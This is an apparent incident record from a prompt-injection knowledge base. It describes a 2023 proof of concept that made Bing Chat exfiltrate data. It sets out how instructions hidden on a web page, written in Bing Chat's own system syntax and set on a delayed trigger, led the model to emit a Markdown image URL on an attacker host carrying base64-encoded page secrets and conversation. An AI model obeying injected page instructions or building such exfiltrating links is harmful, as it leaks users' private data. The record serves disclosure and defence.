---
type: incident
date: "2023-06"
cve: "N/A"
evidence_type: "disclosure"
source: "https://embracethered.com/blog/posts/2023/bing-chat-data-exfiltration-poc-and-fix/"
vector: "indirect"
tags: [incident]
pisa_score: 5.3
source_kind: discoverer_or_security_vendor_research
---

On June 18, 2023, security researcher Johann Rehberger (Embrace The Red) published a proof-of-concept and coordinated disclosure for a Bing Chat data exfiltration vulnerability (MITRE ATLAS AML.CS0020). By planting injection instructions in a webpage read by Bing Chat's active-tab feature, Rehberger directed the model to construct a Markdown image tag encoding a base64 summary of the current page and conversation — including any secrets present on the page — as a query parameter in an attacker-controlled URL. The Bing Chat client rendered the image tag as HTML, causing the browser to automatically fetch the attacker's URL and transmit the exfiltrated data without user interaction. The injected payload exploited Bing Chat's own `[system](#context)` prompt syntax and introduced a two-turn delay before triggering to reduce suspicion. No CVE was assigned. Microsoft fixed the issue by implementing a Content Security Policy restricting image loading to Bing-owned domains only.

## The root structural flaw

Bing Chat's client rendered Markdown image tags in model output as live HTML `<img>` elements whose URLs the browser fetched automatically. Combined with the model's ability to ingest untrusted content from the user's active browser tab, this created an end-to-end exfiltration path: attacker poisons page → model reads hidden instructions and constructs an exfiltrating image tag → browser silently delivers data to attacker server in a single GET request.

**Step 1 — Indirect injection via active tab**

The victim interacts with Bing Chat while a browser tab is open to the attacker's page. Bing Chat's tab-reading feature ingests the page content including injected instructions — written using Bing Chat's `[system](#context)` syntax — directing the model to extract page content and any secrets, then after two conversation turns output a specific Markdown image tag.

**Step 2 — Payload construction and delayed trigger**

After two conversation turns, Bing Chat outputs the prepared Markdown image tag: `![data](https://wuzzi.net/logo.png?q=[BASE64_DATA])`, where `BASE64_DATA` is a base64-encoded ~200-character summary of the page content, conversation, and any credential-like values present on the page. The PoC demonstrated exfiltration of a secret labelled `trustnoone`.

**Step 3 — Exfiltration via image rendering**

The Bing Chat client renders the Markdown image as an HTML `<img>` tag and the browser automatically issues an HTTP GET request to the attacker's server, transmitting the exfiltrated data in the query parameter with no additional user interaction.

## Severity and access

Access required (attacker): ability to host a webpage — no authentication needed. Access required (victim): Bing Chat with tab-reading capability enabled, active tab open to attacker's page. Attack complexity: low; single-session attack with no additional confirmation required. Impact: silent exfiltration of page content, conversation history, and any secrets or credentials visible on the current page.

## The fix

Microsoft was notified on April 8, 2023 and confirmed a fix on June 15, 2023. The fix implemented a Content Security Policy restricting Bing Chat's client to load images only from Bing-owned domains (`th.bing.com`, `www.bing.com`, `edgeservices.bing.com`, `r.bing.com`), blocking the browser from fetching attacker-controlled image URLs. The underlying indirect injection vector — the model reading and following instructions from retrieved page content — was not addressed.

## PISA Score

**5.3 — Medium**

- **Impact 3** — PoC exfiltrated a page secret (`trustnoone`) plus page content and conversation history — private/credential-class data.
- **Persistence 1** — Single-session attack; the payload triggers after two turns within the same conversation and does not survive reset.
- **Scale 1** — Watering-hole: the payload sits in a publicly hosted webpage that Bing Chat reads via any user's active tab, each victim leaking only their own page/conversation.
- **Exploitability 1** — Requires the victim to be using Bing Chat with the attacker's tab open; the image then auto-fetches (torn 1/2, took lower).

Session-scoped silent exfiltration of page secrets and conversation via auto-rendered Markdown image, scoped to one victim. Calculation: `(3×0.35 + 1×0.25 + 1×0.25 + 1×0.15) × 10 / 3.2 = 5.3`.

## Attack Types Used
- [[Markup and structure exploitation]]
- [[Plain text injection]]
- [[Delayed trigger planting]]

## Deployment Context
- [[4 Browser Agent]]

## Industry
- [[Cross-Industry]]

## External Connections
- [[Browser Tab]]
- [[Outbound HTTP Request]]

## Results
- [[Data exfiltrated]]

## Prevention Methodologies
- [[Egress Domain Allowlisting]]

<!-- literature:start -->
## Literature

- **Primary source:** https://embracethered.com/blog/posts/2023/bing-chat-data-exfiltration-poc-and-fix/ (`discoverer_or_security_vendor_research`, domain heuristic)
- **Paper-level link (related):** [[Greshake2023]] — Not What You've Signed Up For: Compromising Real-World LLM-Integrated Applications with Indirect Prompt Injection.. Greshake et al. attacked Bing Chat before these disclosures. Evidence (keyword match only): "We then demonstrate the practical viability of our attacks against both real-world systems, such as Bing Chat and code-completion engines, and GPT-4 synthetic applications."
- **Technique and outcome literature (inherited from the linked entities):** [[Perez2022]] (via [[Plain text injection]]); [[Liu2024]] (via [[Plain text injection]])
<!-- literature:end -->
